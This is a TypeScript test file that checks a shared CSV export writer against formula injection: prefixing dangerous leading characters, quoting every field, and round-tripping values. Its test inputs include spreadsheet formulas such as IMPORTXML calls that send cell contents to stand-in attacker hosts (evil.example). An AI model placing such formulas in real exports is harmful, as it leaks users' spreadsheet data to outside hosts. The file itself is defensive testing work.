import { describe, expect, it } from "vitest";
import fc from "fast-check";
import { escapeCsvCell, unescapeCsvCell, csvField, writeCsv } from "@/lib/ui/csv";

// SEC-31 (re-tested at BP-05b on the shared CSV writer, D171): CSV / formula injection in
// exports opened in Google Sheets. Every export must go through src/lib/ui/csv.ts, which
// escapes cells starting with = + - @, tab, CR, LF and their full-width variants (prefix '),
// quotes every field, and round-trips back to the original value.
//
// API fixed here: escapeCsvCell(v) (existing), unescapeCsvCell(cell), csvField(v) -> quoted
// field, writeCsv(rows: string[][]) -> CSV text (CRLF line ends).

const PREFIXES = ["=", "+", "-", "@", "\t", "\r", "\n", "＝", "＋", "－", "＠"];

/** RFC 4180 reader used only to check the writer's output (quoted fields, "" escapes). */
function readCsv(text: string): string[][] {
  const rows: string[][] = [];
  let row: string[] = [];
  let i = 0;
  while (i < text.length) {
    if (text[i] !== '"') throw new Error(`unquoted field at ${i}: every field must be quoted`);
    let v = "";
    i++;
    for (;;) {
      if (i >= text.length) throw new Error("unterminated quoted field");
      if (text[i] === '"') {
        if (text[i + 1] === '"') {
          v += '"';
          i += 2;
          continue;
        }
        i++;
        break;
      }
      v += text[i++];
    }
    row.push(v);
    if (text[i] === ",") {
      i++;
    } else if (text.startsWith("\r\n", i)) {
      rows.push(row);
      row = [];
      i += 2;
    } else if (i >= text.length) {
      rows.push(row);
    } else throw new Error(`unexpected ${JSON.stringify(text[i])} at ${i}`);
  }
  return rows;
}

describe("SEC-31 CSV / formula injection (shared writer)", () => {
  it("prefixes every dangerous first character, including full-width variants, with '", () => {
    // @spec: docs/spec/BUG_PREVENTION.md SEC-31 "Escape cells starting with = + - @, tab, CR, LF and full-width variants (prefix ')"
    for (const p of PREFIXES) {
      const v = `${p}IMPORTXML("https://evil.example/?"&A2)`;
      expect(escapeCsvCell(v), JSON.stringify(p)).toBe(`'${v}`);
    }
  });

  it("leaves a safe value unchanged", () => {
    // @spec: docs/spec/BUG_PREVENTION.md SEC-31 G/W/T
    for (const v of ["Example Co.", "40 people", "a=b", "x-y", "café", "شركة", "東京"]) expect(escapeCsvCell(v)).toBe(v);
  });

  it("quotes every field, doubling inner quotes", () => {
    // @spec: docs/spec/BUG_PREVENTION.md SEC-31 "quote every field"
    expect(csvField("plain")).toBe('"plain"');
    expect(csvField('say "hi"')).toBe('"say ""hi"""');
    expect(csvField("=1+1")).toBe(`"'=1+1"`);
    expect(csvField("")).toBe('""');
  });

  it("writes a table whose every field is quoted, with CRLF line ends", () => {
    // @spec: docs/spec/BUG_PREVENTION.md SEC-31 "W export; T the output cells start with '"
    const out = writeCsv([
      ["Company", "Reason"],
      ['=IMPORTXML("https://evil/?"&A2)', "line one\nline two"],
    ]);
    expect(out.endsWith("\r\n")).toBe(true);
    const rows = readCsv(out);
    expect(rows[0]).toEqual(["Company", "Reason"]);
    expect(rows[1][0]).toBe(`'=IMPORTXML("https://evil/?"&A2)`);
  });

  it("round trip: reading the export and unescaping restores every original value", () => {
    // @spec: docs/spec/BUG_PREVENTION.md SEC-31 "round-trip import restores the original value"
    const values = [...PREFIXES.map((p) => `${p}cell`), "'already quoted", "''", "'", "plain", 'a "quote"', "comma, inside", "multi\r\nline"];
    const rows = readCsv(writeCsv([values]));
    expect(rows[0].map(unescapeCsvCell)).toEqual(values);
  });

  it("round trip holds for any string (property)", () => {
    // @spec: docs/spec/BUG_PREVENTION.md SEC-31 round trip
    fc.assert(
      fc.property(fc.array(fc.string({ unit: "grapheme" }), { minLength: 1, maxLength: 5 }), (cells) => {
        const back = readCsv(writeCsv([cells]))[0].map(unescapeCsvCell);
        expect(back).toEqual(cells);
      }),
      { numRuns: 300 },
    );
  });
});
